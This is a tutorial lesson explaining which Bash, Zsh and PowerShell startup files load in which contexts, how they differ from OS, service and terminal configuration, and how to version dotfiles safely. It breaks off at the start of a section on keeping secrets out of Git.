# Managing Dotfiles and Distinguishing Shell Configuration from OS Configuration

## 1. Real-World Problem: Why Does the Terminal Work While CI Fails?

You add `export PATH="$HOME/.local/bin:$PATH"` to `~/.bashrc` and see `my-tool` run in your terminal. Yet in CI, a system service, or a non-interactive shell, `my-tool` gives "command not found." Conversely, editing terminal theme settings changes text color, yet never updates `PATH` inside an already-running service.

The script is not necessarily broken. Usually you have **placed configuration in the wrong layer or at the wrong startup point**. A shell session, terminal emulator, operating system, and background process have different configuration-loading mechanisms.

This lesson belongs to the **Startup Configuration** chapter of the **OPERATING_SYSTEM_SHELL_AND_ENVIRONMENT** module. The module's goal is mastering shells, paths, quoting, environment variables, I/O streams, pipelines, and exit codes; practicing scripting, process control, `PATH` setup, and comparing Bash with PowerShell for safe, testable automation.

The lesson focuses on two questions:

1. **Which dotfile is read, under what circumstances, by which program?**
2. **Does that setting affect only the shell, or does it truly belong to OS, terminal, application, or service configuration?**

After this lesson, you will be able to identify Bash and PowerShell startup files accurately, organize version-controlled dotfiles, protect secrets, write conditional configs, and verify whether a target process actually receives a setting.

## 2. "Dotfile" Does Not Mean "Operating System Configuration"

On Unix and macOS, names starting with a dot are treated by file-management tools as **hidden from default listings**. Many programs use these files to store user-level settings:

- `~/.bashrc`: contents typically executed by interactive non-login Bash at startup.
- `~/.bash_profile`: file that a Bash login shell may read.
- `~/.zshrc`: Zsh interactive configuration.
- `~/.config/...`: location following XDG conventions for many apps.
- `~/.gitconfig`: Git user configuration.
- `~/.ssh/config`: SSH client-side configuration.

However, **a file starting with a dot does not automatically govern the whole machine**. `~/.bashrc` normally affects only Bash processes that read it, plus child processes launched afterward that inherit exported variables.

Conversely, a file like `/etc/environment` or a systemd unit can participate in session/service configuration at the system layer, without necessarily being read by all shells and processes.

**Rule:** classify configurations by **consuming program**, **impact scope**, **load time**, and **write permissions**, not by whether a filename starts with a dot.

## 3. Layer Diagram: Terminal, Shell, Application, Operating System

```mermaid
flowchart TD
    U["User logs in / creates session"] --> OS["OS session or process launcher"]
    OS --> T["Terminal emulator / SSH / CI runner"]
    OS --> S["Service manager / scheduler"]
    T --> SH["Bash, Zsh, or PowerShell"]
    SH --> APP["CLI and child processes"]
    S --> SRV["Service process"]
    D1["Shell startup files / profile"] -. "Read conditionally by shell" .-> SH
    D2["Terminal settings"] -. "Read by terminal" .-> T
    D3["App dotfiles / XDG config"] -. "Read by app" .-> APP
    D4["Service unit / OS policy / environment"] -. "Applied by launcher" .-> OS
    D5["Service configuration"] -. "Read by service" .-> SRV
```

Dashed arrows depict **configuration relationships**, not a fixed startup order across all OSes. For example, a terminal may launch from a graphical session, while a CI runner typically has no interactive terminal at all.

| Layer | Examples | Primary effect | Avoid assuming |
|---|---|---|---|
| Terminal emulator | Themes, fonts, shortcuts, windows | UI and terminal device | Automatically changing service variables |
| Shell startup | `~/.bashrc`, PowerShell profile | Aliases, functions, prompts, shell vars | Read by every process |
| Application config | `~/.gitconfig`, `~/.config/tool/config` | Specific app behavior | Changing global OS settings |
| Login/session environment | PAM/login manager, OS user environment | Values passed into spawned processes | Auto-updating running processes |
| Service manager | systemd unit, Task Scheduler | How services run, env, account, restarts | Must load shell profiles |
| OS policy/system config | ACLs, registry/system settings, system-wide rules | Machine or user behavior per OS mechanism | Safely editable via user dotfiles |

## 4. Environment Variables Are Snapshots Passed to Child Processes

When a new process is created, it typically receives a **set of environment variables from its initiator**, subject to specific APIs and configurations. Afterward, editing `PATH` in one shell does not alter the environment of other running processes or the parent process.

```bash
# Run in a subshell to leave working session variables unchanged:
(
  unset MY_EXAMPLE_VAR
  MY_EXAMPLE_VAR='shell variable only'

  # Child does not see unexported variables:
  bash -c 'printf "Child sees <%s>\n" "${MY_EXAMPLE_VAR-}"'

  export MY_EXAMPLE_VAR
  bash -c 'printf "Child after export <%s>\n" "$MY_EXAMPLE_VAR"'
)
```

In this example, `export` makes the variable part of the environment Bash prepares for **subsequent** child processes. It does not "save the variable permanently in the OS," alter already-running processes, or edit terminal emulator config.

A change in `~/.bashrc` affects only Bash sessions **that actually read that file** (or intentionally source it) and processes spawned after it executes. Opening a new tab vs logging in again has different effects depending on shell invocation.

## 5. Configuration Scope: Process, User, Host, and Service

Ask *who needs to consume this value?*

| Need | Reasonable scope | Example implementation |
|---|---|---|
| Personal aliases and prompt when typing | Interactive shell | `~/.bashrc`, PowerShell profile |
| Functions used inside scripts | Script/module with declared dependencies | Explicitly load library |
| `PATH` for Bash terminals | Eligible Bash shells | Context-appropriate startup file |
| `PATH` for a CI job | CI step or runner config | Job environment |
| API key for a service | Secret store/credential mechanism | Inject into service via secure channel |
| Variables for a `systemd` service | Appropriate unit/drop-in/`EnvironmentFile` | Service manager, not `~/.bashrc` |
| Terminal colors/fonts | Terminal settings | Terminal emulator config |
| File associations, permissions, or OS policies | OS mechanisms | Admin/policy management |

**Do not promote personal settings to system-wide just "so a command runs."** Changing system-wide `PATH` or editing files in `/etc`/Registry can affect unintended programs. Prefer the narrowest scope that meets requirements.

## 6. Before Editing, Identify the Running Shell and Operating Mode

A terminal session may be configured for Bash, Zsh, PowerShell, Fish, or another shell. `$SHELL` on Unix usually indicates the account's configured login shell, **not necessarily the currently running shell program**.

In Bash:

```bash
printf 'Bash version: %s\n' "$BASH_VERSION"
printf 'Shell flags: <%s>\n' "$-"

case $- in
  *i*) printf 'This is an interactive Bash session\n' ;;
  *)   printf 'This is a non-interactive Bash session\n' ;;
esac

if shopt -q login_shell; then
  printf 'This is a Bash login shell\n'
else
  printf 'This is not a Bash login shell\n'
fi
```

The `i` flag in `$-` indicates interactive Bash; `shopt -q login_shell` identifies a Bash login shell. The two axes **interactive** and **login** are independent. A shell can be interactive without login, login without interactive, or both.

In PowerShell:

```powershell
$PSVersionTable.PSVersion
$PSVersionTable.PSEdition
$Host.Name
```

That gives runtime/host info, without telling you whether all profiles were loaded. PowerShell may have been launched with `-NoProfile` or inside a custom host.

## 7. Bash Matrix: Login and Interactive Are Two Different Axes

| Typical Bash invocation | Interactive? | Login? | Config read per primary rules |
|---|---|---|---|
| `bash` with an interactive terminal | Yes | No | `~/.bashrc` |
| `bash -i` | Yes | No | `~/.bashrc` |
| `bash -l` in terminal | Yes | Yes | `/etc/profile` and first matching user login file |
| `bash -lc 'command'` | No | Yes | Login startup files |
| `bash -c 'command'` | No | No | Does not auto-read `~/.bashrc`; may read `BASH_ENV` if set |
| `bash --noprofile` in login context | Depends | Possibly | Skips login startup files |
| `bash --norc -i` | Yes | No | Skips `~/.bashrc` |

Login Bash normally reads `/etc/profile` (if present), then tries **the first readable file** in order:

1. `~/.bash_profile`
2. `~/.bash_login`
3. `~/.profile`

**Does not read all three automatically.** If `~/.bash_profile` exists and is readable, `~/.profile` is skipped by Bash under this selection rule. Thus, creating a new `~/.bash_profile` can accidentally drop settings previously kept in `~/.profile`.

Distributions may add conventions like `/etc/bash.bashrc` or `/etc/profile.d/*.sh`; they are not guaranteed to be read directly by Bash identically across every OS.

## 8. Bash: `~/.bashrc` Is for Interaction, Not All Scripts

`~/.bashrc` is usually where you place:

- Aliases for shorthand typing in a terminal.
- `PS1` prompts and command completions.
- Interactive shell key bindings and history settings.
- User helper functions.
- Interactive options like `ls` colors after checking capabilities.

Example with an interactive check:

```bash
# Example ~/.bashrc content; do not execute to write files.
case $- in
  *i*) ;;
  *) return ;;
esac

# Place only items serving interactive sessions below.
alias ll='ls -l'
```

`return` here is valid when sourced or when Bash reads startup files; **do not paste standalone `return` at top level of an executable script** treating it as an exit code. In a real `~/.bashrc`, use an explicit guard so commands like `stty`, `tput`, or prompts do not break non-interactive sessions that may load the file through other mechanisms.

If a script needs an alias or function from `~/.bashrc` to work, that is usually a **hidden dependency**. Better to load a script library explicitly or invoke executables via explicit argv.

## 9. Bash: `~/.bash_profile` and `~/.profile` Are for Login Contexts

A login startup file usually sets login-session environment and loads interactive config if appropriate.

```bash
# Example ~/.bash_profile:
# Load .bashrc only when shell is interactive and file is readable.
if [[ $- == *i* && -r $HOME/.bashrc ]]; then
  . "$HOME/.bashrc"
fi

# Environment setup genuinely needed for login sessions can be placed separately.
```

In many system setups, `~/.bash_profile` may also load `~/.profile` if designed that way; that is an **explicit** action, not default Bash behavior when seeing both files.

`~/.profile` is a convention across many POSIX login shells and login/session managers. Never put Bash-only syntax like arrays or `[[ ]]` into `~/.profile` if `/bin/sh` or other shells may read it.

## 10. Non-Interactive Bash and the `BASH_ENV` Variable

When Bash runs **non-interactively and non-login** in ordinary Bash mode, it can use `BASH_ENV` as the path to a file read before executing the script:

```bash
# Illustrative pattern; do not use to alter machine config:
# BASH_ENV=/absolute/path/to/ci-env.bash bash -c 'printf "%s\n" "$VAR"'
```

Important traits:

- `BASH_ENV` must be passed via environment if child Bash should receive it.
- Bash opens the specified file; it **does not search `PATH`** by name.
- `BASH_ENV` is not guaranteed compatible with POSIX `sh`, Zsh, or PowerShell.
- It can become a **dangerous hidden dependency** if read from an untrusted path.
- Login invocations, `sh`-named shells, or privileged environments may follow different rules.

Beyond standard rules, Bash has special handling when detecting non-interactive commands launched by remote shell daemons (such as certain SSH invocations); in some cases Bash may read `~/.bashrc`. Therefore, **never assume non-interactive strictly never loads bashrc**. Inspect the exact invocation and guard interactive UI code with side effects.

For critical CI scripts, **initialize dependencies explicitly** rather than relying on user profiles or an uncontrolled `BASH_ENV`.

## 11. Bash: Why Can `bash -lc` and `bash -c` Differ?

Same command:

```bash
bash -c 'printf "PATH=%s\n" "$PATH"'
bash -lc 'printf "PATH=%s\n" "$PATH"'
```

The first launches non-interactive non-login Bash; the second requests login behavior. The two processes can have different `PATH` values if a login profile modifies the environment.

That does not mean fixing every script bug by replacing `bash -c` with `bash -lc`. Doing so ties scripts to profile code, which may print unexpected output, alter `PATH` or shell options, and enlarge the failure/security surface.

**Stronger fix:** declare needed variables/commands directly in the launcher, CI config, or script, while reserving startup files for user-session preferences.

## 12. Bash Logout Files Should Not Be Used as General Cleanup

A Bash login shell can read `~/.bash_logout` when an **interactive login shell** ends under eligible conditions. It is not a cleanup hook guaranteed to run after every script, crash, or `SIGKILL`.

- Non-interactive scripts do not automatically use `~/.bash_logout` for cleanup.
- Abrupt terminal termination does not guarantee home files run.
- Never wipe system-wide data, delete tokens, or mass-kill processes in logout files.
- Resource cleanup for a script belongs inside the **script itself**, e.g., `trap ... EXIT` when appropriate.

Use logout files for light, clearly scoped user-session actions; never replace schedulers/supervisors or crash recovery.

## 13. Zsh: Startup Files Have a Different Order from Bash

Many modern macOS machines use **Zsh** as the default login shell. Do not copy Bash files verbatim to Zsh assuming the same reading order.

Brief overview of common Zsh files:

| File | Zsh context normally reading it | Suitable content |
|---|---|---|
| `~/.zshenv` | Nearly every Zsh launch | Minimal config; avoid output and expensive commands |
| `~/.zprofile` | Login shell | Environment needed at login |
| `~/.zshrc` | Interactive shell | Prompts, aliases, completions |
| `~/.zlogin` | Login shell, after interactive config stage | Login-specific logic, considering side effects |
| `~/.zlogout` | When login shell exits per Zsh rules | Very limited logout actions |

Zsh also has corresponding system files such as `/etc/zshenv`, `/etc/zprofile`, and `/etc/zshrc` per OS/config; exact paths depend on build options and `ZDOTDIR`.

**Be especially careful with `.zshenv`:** since it is read even when non-interactive, placing banners, `stty`, network calls, or heavy plugins here slows every `zsh -c`, breaks scripts, or emits unexpected output.

Example logic belonging in `~/.zshrc`:

```zsh
# Illustrative template inside .zshrc:
alias ll='ls -l'
# Prompt/completion setup strictly for interactive shells.
```

`.bashrc` and `.zshrc` are not the same file. If both shells need a shared variable, organize **separate portable data/logic** and load it in each startup file; never source Bash-only code from Zsh.

## 14. Do Not Turn `~/.profile` into a Universal File for All Shells

`~/.profile` is meaningful to many shells/login mechanisms, yet is not a "universal config file always read by every shell." For instance:

- Login Bash reads `~/.profile` **only when** no higher-priority user login file exists, unless sourced manually.
- Zsh normally uses `~/.zprofile`, not treating `~/.profile` as its main startup file by default.
- Fish has different syntax from Bash/POSIX shells; it cannot source a file full of `export` statements expecting Bash semantics.
- GUI login sessions and background services may skip `~/.profile` completely.

To share a few simple values across environments, use a **non-executable config data file** with dedicated loaders per runtime. That is safer than sourcing one shell-code file expecting every program to understand it identically.

**Never treat `source` as a parser for arbitrary `KEY=VALUE` files.** Sourcing **executes code**, so the file must carry ownership/trust matching a script.

## 15. PowerShell: `$PROFILE` Is Not Just One File

PowerShell uses **profile scripts** for startup customization. `$PROFILE` normally points to the *current user, current host* profile, while also providing properties pointing to other scopes:

```powershell
$PROFILE
$PROFILE.CurrentUserCurrentHost
$PROFILE.CurrentUserAllHosts
$PROFILE.AllUsersCurrentHost
$PROFILE.AllUsersAllHosts
```

Profiles are typically applied from broadest to narrowest scope:

1. **AllUsersAllHosts**
2. **AllUsersCurrentHost**
3. **CurrentUserAllHosts**
4. **CurrentUserCurrentHost**

A given file may **not exist**; `$PROFILE` gives the expected path rather than proving it was loaded. Whether it is read depends on invocation, host, startup flags, and platform execution policy.

| Scope | Intent | Caution |
|---|---|---|
| AllUsersAllHosts | Shared defaults for all eligible users/hosts | Admin privileges and broad impact |
| AllUsersCurrentHost | Shared settings for one PowerShell host | Host name/path may vary |
| CurrentUserAllHosts | User config across multiple hosts | Avoid unsuitable output/side effects |
| CurrentUserCurrentHost | Customizations for active host | Fits prompts, key bindings, themes |

**Never edit an AllUsers profile just to change one person's prompt.** Privileges and scope are part of design.

## 16. PowerShell: Profile Paths Differ Between Windows PowerShell 5.1 and PowerShell 7+

Profile paths can vary by version, OS, user home, and host. **Common** Windows examples:

```text
Windows PowerShell 5.1:
  Documents\WindowsPowerShell\Microsoft.PowerShell_profile.ps1

PowerShell 7+:
  Documents\PowerShell\Microsoft.PowerShell_profile.ps1

Another PowerShell host, such as an editor, may use its own
CurrentUserCurrentHost filename.
```

Never hardcode these paths when writing installers or dotfile-management scripts. **Query the target PowerShell instance itself via `$PROFILE`** and its properties, since Documents may be redirected and PowerShell on macOS/Linux uses different conventions.

Read-only inspection, writing nothing:

```powershell
$profiles = [ordered]@{
    CurrentUserCurrentHost = $PROFILE.CurrentUserCurrentHost
    CurrentUserAllHosts    = $PROFILE.CurrentUserAllHosts
    AllUsersCurrentHost    = $PROFILE.AllUsersCurrentHost
    AllUsersAllHosts       = $PROFILE.AllUsersAllHosts
}

foreach ($name in $profiles.Keys) {
    $path = $profiles[$name]
    [pscustomobject]@{
        Scope  = $name
        Path   = $path
        Exists = Test-Path -LiteralPath $path
    }
}
```

This is an **inventory**, not an invitation to create all four files. Create and maintain only profiles genuinely needed for a defined purpose.

## 17. PowerShell: `-NoProfile` and Profile Side Effects

PowerShell can be invoked with `-NoProfile` to skip loading profile scripts:

```powershell
# Illustrative pattern for PowerShell 7+ if pwsh executable is installed:
# pwsh -NoProfile -NonInteractive -Command 'Get-Date'

# Matching pattern on Windows PowerShell 5.1:
# powershell.exe -NoProfile -NonInteractive -Command 'Get-Date'
```

In CI and automated scripts, `-NoProfile` helps reduce reliance on the running account's dotfiles. However:

- It **does not erase environment passed by the parent process**.
- It does not automatically disable all modules/configs of invoked applications.
- It does not change OS permissions or effective execution policy.
- A script can still `. ./something.ps1` or `Import-Module` explicitly in its own code.

**Do not use profiles to silently import modules that production scripts require.** Declare modules, versions, and import logic inside the script itself or deployment configuration.

## 18. PowerShell: Distinguishing Session Variables and Environment

`$x` is a PowerShell variable. `$env:NAME` accesses an environment variable of the current PowerShell process:

```powershell
$sessionOnly = 'temporary'
$env:MY_DEMO_ENV = 'passed-to-child'

Write-Output "Session variable: $sessionOnly"
Write-Output "Environment variable: $env:MY_DEMO_ENV"

Remove-Item Env:MY_DEMO_ENV
Remove-Variable sessionOnly
```

Editing `$env:MY_DEMO_ENV` does not automatically persist the value into Windows Registry/user environment or PowerShell profiles. Already-running processes **do not receive the new value** merely because the current session modified it.

On Windows, user/machine environment variables can be managed via OS APIs or settings. API example:

```powershell
# ILLUSTRATION ONLY; do not run to alter OS settings:
# [Environment]::SetEnvironmentVariable('MY_TOOL_HOME', 'C:\Tools', 'User')
```

This operates on the **persistent user environment layer on Windows**, not equivalent to setting `$env:...` in the current process; running processes may keep old snapshots.

## 19. Terminal Themes and PowerShell Profiles Adjust Two Different Things

For example, consider what controls what:

- **Fonts, sizes, themes, shortcuts, and tab titles:** managed by the terminal emulator/host.
- **PowerShell prompts, aliases, functions, and completions:** managed by PowerShell profiles or matching modules.
- **Environment variables of a PowerShell process:** inherited from parent process or set in session/startup.
- **Windows login settings and permissions:** managed by OS/policy.

A terminal emulator may use its own JSON/UI settings. A PowerShell profile is a `.ps1` script; **never paste terminal JSON settings into a PowerShell profile**, or PowerShell syntax into `settings.json` expecting the terminal to execute it.

Similarly, ANSI colors/`$PSStyle` in PowerShell do not change the entire terminal's font theme. Terminals can also host Bash, `cmd.exe`, and other programs inside the same UI.

## 20. Linux: `/etc/profile`, `/etc/environment`, and Application Config Differ

Common names, **without a single mandatory rule enforced identically by every distribution**:

| Location | Typical layer | Important notes |
|---|---|---|
| `/etc/profile` | Startup for many Bourne-style login shells | Which shells load it depends on invocation |
| `/etc/profile.d/` | Convention scripts `/etc/profile` may source | Not a directory executed directly by the kernel |
| `/etc/bash.bashrc` | System-wide interactive Bash config on some distros | Not a universal Bash startup file |
| `/etc/environment` | Environment loaded by certain login/PAM mechanisms | **Not a standard shell script** to `source` casually |
| `/etc/systemd/system/*.service` | systemd service unit/config | Service manager determines environment |
| `/etc/ssh/sshd_config` | SSH server configuration | Not a dotfile and does not edit `PATH` for all apps |
| `~/.ssh/config` | Per-user SSH client config | Not server config |
| `~/.config/app/...` | User application config | Read only by the matching application |

**In particular:** many systems treat `/etc/environment` as a simple variable-assignment file, without full shell expansion, `export`, functions, or pipelines. Writing `PATH="$HOME/bin:$PATH"` here **does not carry the same semantics** as in `~/.bashrc`.

Learners are advised not to edit `/etc/*` files without specific admin needs, backups, and reload understanding. In this documentation, all OS-config examples are purely for classification.

## 21. `systemd` Services Do Not Automatically Source `~/.bashrc`

A service started by `systemd` normally bypasses interactive Bash startup. If the service needs `PATH`, API key references, or a working directory, configure them **in the service manager/app deployment**, rather than expecting an admin to have opened a terminal and run `export`.

**Illustrative service config example** (do not apply to live machines):

```ini
[Service]
User=appuser
WorkingDirectory=/srv/my-app
Environment="APP_MODE=production"
ExecStart=/usr/local/bin/my-app
```

Directives like `Environment=` belong to systemd unit configuration grammar, **not `~/.bashrc` syntax**. Some versions/setups allow `EnvironmentFile=` to load variable files, yet formatting/expansion follows systemd rules, not shell scripts.

To make a service config edit take effect, update the unit/drop-in per privileges and restart/reload using proper operational procedures. A running process does not automatically pick up new values.

For services run by user managers, cron, containers, or Kubernetes, launcher rules differ; do not overgeneralize systemd across all Linux environments.

## 22. macOS: Zsh and `launchd`/GUI Environments Are Two Separate Layers

On macOS, terminals may open Zsh login shells, yet GUI apps and tasks launched by **`launchd`** do not necessarily obtain environments by sourcing `~/.zprofile` or `~/.zshrc`.

Cases to separate:

- **Zsh terminal:** startup files per how Zsh is invoked.
- **GUI app opened from Dock/Finder:** environment depends on Launch Services/`launchd` and app launchers.
- **LaunchAgent/LaunchDaemon:** configured via `launchd` mechanisms; does not read user dotfiles by default.
- **Tools launched from an IDE:** the IDE can construct a different process environment from terminal tabs.
- **SSH sessions:** login/non-login/PTY depend on connection method.

Hence, a `PATH` set in `.zshrc` can work in a terminal yet be absent in services or GUI apps. Fix **the exact launcher** or specify explicit executable paths, rather than trying to source interactive profiles inside every process.

## 23. Windows: Process/User/Machine Environments Are Three Different Scopes

On Windows, environment variables are commonly categorized by scope:

- **Process:** current snapshot; modifiable via `$env:...` in PowerShell.
- **User:** persistent account-level environment config, applied to new processes via OS/session mechanisms.
- **Machine:** machine-wide environment config, broad impact and usually requiring administrative privileges.

When User/Machine environment changes, **already-running processes are not reliably updated automatically**. Even a new terminal opened from an old parent process can continue inheriting the old environment until the launcher/session refreshes.

For `PATH` on Windows, note:

- The `PATH` separator is `;`, not `:` like Unix.
- Paths with spaces must be passed properly to receiving programs.
- Never copy Bash `export PATH=...` into PowerShell profiles.
- Never alter Machine `PATH` just for one user tool.
- In scripts/CI, use explicit executable paths or job environments.

**Do not advise "running PowerShell as Administrator" as a generic config fix.** Elevated privileges widen risk without fixing misplaced configuration layers.

## 24. XDG Base Directory: Dotfile Management Convention for Applications

On many Unix systems, the XDG Base Directory Specification defines standard locations:

| Variable | Typical default inferred when unset | Data category |
|---|---|---|
| `XDG_CONFIG_HOME` | `$HOME/.config` | User configuration |
| `XDG_DATA_HOME` | `$HOME/.local/share` | Application data |
| `XDG_CACHE_HOME` | `$HOME/.cache` | Regenerable cache |
| `XDG_STATE_HOME` | `$HOME/.local/state` | Per-user state |
| `XDG_RUNTIME_DIR` | Supplied by login/session manager; no universal fallback | Sockets, PID/lock/runtime objects |

Not every application honors these variables. Older programs may still read `~/.toolrc`; newer ones may read `~/.config/tool/config.toml` or a flag-specified path.

`XDG_RUNTIME_DIR` differs from config directories: it carries permission, privacy, and session-lifecycle constraints, and **should never be arbitrarily pointed to `/tmp` or committed to dotfiles**.

Paths in XDG Base Directory variables generally must be **absolute paths** by specification; relative values may be ignored by applications. Do not treat XDG variables as ways to bypass application ownership or sandboxing.

Organizing directories via XDG keeps home tidy, yet **never move application files yourself if the app does not yet support the new path**.

## 25. Application Configuration: Precedence Order Is Not Decided by the Shell

Even when both shells and applications use dotfiles, **the application** decides which files are read and which parameters override which.

For a hypothetical CLI, order might be:

```text
Program built-in defaults
      ↓
System configuration
      ↓
User configuration per XDG or traditional dotfile
      ↓
Project / working directory configuration
      ↓
Environment variables
      ↓
CLI flags
```

This is only **one example of precedence**, not a universal rule for all software. Some tools prioritize environment over flags, some merge lists, some refuse untrusted project configs, and others follow custom rules.

To find a program's effective configuration:

1. Verify the running **executable and version**.
2. Consult the program's own documentation or introspection commands.
3. Check config-path flags, environment overrides, and working directory.
4. Check whether the application reads system/user/project configs and in what order.
5. Inspect **which launcher starts the actual process**.

Never conclude "I edited `~/.config/tool/config`, so it definitely took effect" purely from file existence.

## 26. Dotfiles Under Git: Versioning, Not Syncing Every File in Home

A dotfiles repository can manage **intentionally chosen personal configs**, rather than copying all of `$HOME`:

```text
dotfiles/
  README.md
  shell/
    bashrc
    bash_profile
    common-env.sh
  powershell/
    profile.ps1
  git/
    gitconfig
  terminal/
    theme.example.json
  templates/
    local.env.example
  scripts/
    check-config.sh
```

Every file in the repository should have a **clear purpose, target environment, and installation mechanism**. Host-specific values, tokens/secrets, caches, history, private keys, or runtime outputs do not belong in the repository by default.

Benefits of Git:

- Inspect changes via diffs.
- History and commit messages.
- Review before syncing across multiple machines.
- Roll back managed configurations.
- Check syntax, schemas, and policies in CI.

Yet Git **does not automatically distribute changes to running profiles**, nor make committed secrets safe merely because a repository is private.

## 27. One Repository Does Not Automatically Install Verbatim on Every OS

Example config separation:

| Type | Shareable? | Reason |
|---|---|---|
| Bash-specific aliases | Among compatible Bash setups | Bash syntax differs from PowerShell/Zsh |
| Desired package lists | Per-OS manifests possible | Package names/installers differ |
| Theme color data | Shareable as data source | Terminal settings schemas differ |
| Basic Git aliases | Fairly portable if Git version supports | Shell commands/paths inside aliases may not be portable |
| PowerShell functions | Across compatible PowerShell hosts | `$PSStyle` and modules need version guards |
| Paths `/home/user` or `C:\Users\...` | Should not be hardcoded | Home paths/drives differ |
| SSH host aliases | Need environment-specific policies | Hostnames/keys may be sensitive |
| Secret environment values | **Never** store plaintext in Git | Secret exposure and hard revocation |

Good designs combine **common defaults** with **OS-specific** and **host-local overrides**. For instance, `~/.config/my-dotfiles/local.sh` is loaded by scripts when present, while staying outside Git and loaded only if ownership/permissions are verified.

## 28. Dotfile Installation Techniques: Copy, Symlink, or Dedicated Managers

| Deployment method | Advantage | Risks / limitations |
|---|---|---|
| Copy files to target | Simple; target works independently of repo | Easy drift; editing target does not update source |
| Symlink from home to repo | Single source of truth; repo edits apply immediately | Links break if repo moves; permissions and OS differ |
| Template + render | Handles host/OS differences | Must sanitize inputs; avoid leaking secrets |
| Dotfiles manager | Can automate symlinks/templates/backups | Must understand tool and trust configuration |
| Config management/scheduler | Fits policy-managed machines | Unsuitable for arbitrary user tweaks |

Tools such as GNU Stow or chezmoi can help manage dotfiles per your chosen model, yet **are not required** to understand the mechanics. Do not pick a tool merely for popularity; evaluate transparency, rollback, portability, and testability.

Unix symlink illustration—**do not run before inspecting the target**:

```bash
# Example linking method only; DO NOT auto-replace ~/.bashrc:
# ln -s "$HOME/dotfiles/shell/bashrc" "$HOME/.bashrc"
```

If the target is already a real file, an arbitrary overwrite can destroy old contents. Before acting, distinguish regular files, valid symlinks, broken symlinks, and files managed by the system or another tool.

## 29. Never Use `ln -sf` or `cp -f` as a Default Installation Workflow

Forced-overwrite commands can destroy working configurations:

```bash
# DO NOT run blindly:
# ln -sf "$repo/bashrc" "$HOME/.bashrc"
# cp -f "$repo/bashrc" "$HOME/.bashrc"
# rm "$HOME/.bashrc"
```

A bootstrapper should perform **preflight checks**:

1. Compute exact source repo and target paths.
2. Verify the source is a managed file with trusted owner/permissions.
3. Determine whether the target is absent, already the right link, or a file needing backup.
4. If the target has custom content, **do not delete it**; require a merge/backup strategy.
5. Display the planned changes before executing.
6. Create the new symlink/copy only after preserving old content.
7. Verify the final target by reading back link type/target path.
8. Keep a rollback plan in case subsequent shell startup fails.

On Windows, symlinks have requirements and behaviors governed by privileges, Developer Mode, filesystem, and OS version; never assume Unix `ln -s` works in PowerShell.

## 30. Rollback-Capable Dotfile Update Workflow

A profile edit can cause every new terminal to start slowly, print errors, or lose critical `PATH` entries. Follow a workflow:

```mermaid
flowchart TD
    A["Propose dotfile change"] --> B["Review diff + check for secrets"]
    B --> C["Check syntax / run in isolated session"]
    C --> D{"Pass?"}
    D -->|"No"| E["Keep old configuration"]
    D -->|"Yes"| F["Back up target / record target state"]
    F --> G["Deploy symlink/copy via controlled workflow"]
    G --> H["Open new session and smoke test"]
    H --> I{"Behavior right?"}
    I -->|"Yes"| J["Complete; record version"]
    I -->|"No"| K["Roll back to old configuration"]
```

**Do not test solely by sourcing dotfiles directly into an important working shell.** Sourcing executes code in the active session, potentially altering aliases, traps, `PATH`, working directory, or session options.

Use an isolated child shell or test environment to lower risk; for PowerShell profiles, test against the exact target host/version rather than only parser syntax.

## 31. Dotfile Bootstrapping Should Be Idempotent

**Idempotent** means running setup multiple times produces no extra duplicate lines, stacked symlinks, repeated `PATH` entries, or altered contents after the initial setup.

Pattern **to avoid**:

```bash
# Running repeatedly keeps appending duplicate lines:
# echo 'export PATH="$HOME/.local/bin:$PATH"' >> "$HOME/.bashrc"
```

Instead:

- Manage a **clearly owned block** or source a dedicated version-controlled file.
- When using symlinks, check whether the target already points to the right source before creating.
- Leave files untouched if the desired state already holds.
- If inserting, perform semantic comparison rather than grepping a vague fragment.
- Stage changes before committing and keep backups for rollback.

**Idempotence is insufficient if setup deletes unmanaged data.** Bootstrappers must preserve pre-existing user configuration.

## 32. Adding a Personal Directory to Bash `PATH` Without Duplication

A conditional pattern for **intentional Bash startup files**:

```bash
# Add only when directory exists; do not alter caller variables.
_prepend_personal_bin() {
  local user_bin="$HOME/.local/bin"
  [[ -d $user_bin ]] || return 0

  case ":${PATH-}:" in
    *":$user_bin:"*) return 0 ;;  # Entry already exists.
  esac

  if [[ -n ${PATH-} ]]; then
    PATH="$user_bin:$PATH"
  else
    PATH="$user_bin"  # Avoid empty entry representing current directory.
  fi
  export PATH
}

_prepend_personal_bin
unset -f _prepend_personal_bin
```

Comparing `:${PATH-}:` checks for a complete entry instead of a `bin` substring. It assumes the path contains no `:` delimiter and `PATH` follows standard Unix structure.

**Never place directories writable by untrusted users at the front of `PATH`** in privileged scripts. A same-named command can resolve from the new entry before system tools, causing command hijacking.

If a script needs only one specific executable, use a verified path or explicit lookup rather than modifying `PATH` process-wide.

## 33. PowerShell: Conditionally Adding `PATH` in a Profile

Example modifying the **current PowerShell process's environment**, without writing User/Machine `PATH`:

```powershell
$personalBin = Join-Path $HOME 'bin'

if (Test-Path -LiteralPath $personalBin -PathType Container) {
    $separator = [IO.Path]::PathSeparator
    $entries = @($env:PATH -split [regex]::Escape([string]$separator))

    if ($entries -notcontains $personalBin) {
        $env:PATH = "$personalBin$separator$env:PATH"
    }
}
```

On Windows, `[IO.Path]::PathSeparator` is usually `;`; on Unix it is `:`. This string comparison is a basic example; specific filesystems/OSes have case-sensitivity, symlink, path-normalization, and trailing-separator nuances.

**This is not a permanent installation command.** When placed in a profile, it runs each time that profile loads. Editing Windows User/Machine `PATH` is a **separate OS operation** requiring scope management, backups, and proper launcher refreshes.

## 34. Separating Interactive Configuration from Script Dependencies

A design that is usually easier to test separates:

```text
interactive/
  bashrc       # prompt, aliases, history, completion
  profile.ps1  # PowerShell prompt, user functions

scripts/
  lib.sh       # Bash functions intentionally sourced by scripts
  Module.psm1  # PowerShell functions explicitly imported via Import-Module

config/
  app.toml     # Data, not code to source
```

Bash script:

```bash
#!/usr/bin/env bash
# In real scripts, load libraries only from trusted paths.
# . "/absolute/trusted/path/to/lib.sh"
```

PowerShell script:

```powershell
# Import a reliably deployed module; do not depend on profiles:
# Import-Module -Name '/absolute/trusted/path/Module.psm1' -ErrorAction Stop
```

The goal is ensuring **scripts still work cleanly when shells start with no-profile startup**. Aliases serve humans; functions that are software dependencies need versioning, testing, and deterministic loading.

## 35. Secret Management: Git and Profiles Are Not Secret Stores

Data that **should never be committed in plaintext**:

- API tokens, cloud credentials, passwords, and session cookies.
- SSH private keys or any file holding secret keys.
- Connection strings containing passwords.
- `.env` files containing real secrets.
- Terminal history recording commands with tokens.
- Profile copies holding sensitive paths or hostnames if the repo is broadly shared.

You may commit **templates containing no real values**:

```dotenv
# templates/local.env.example
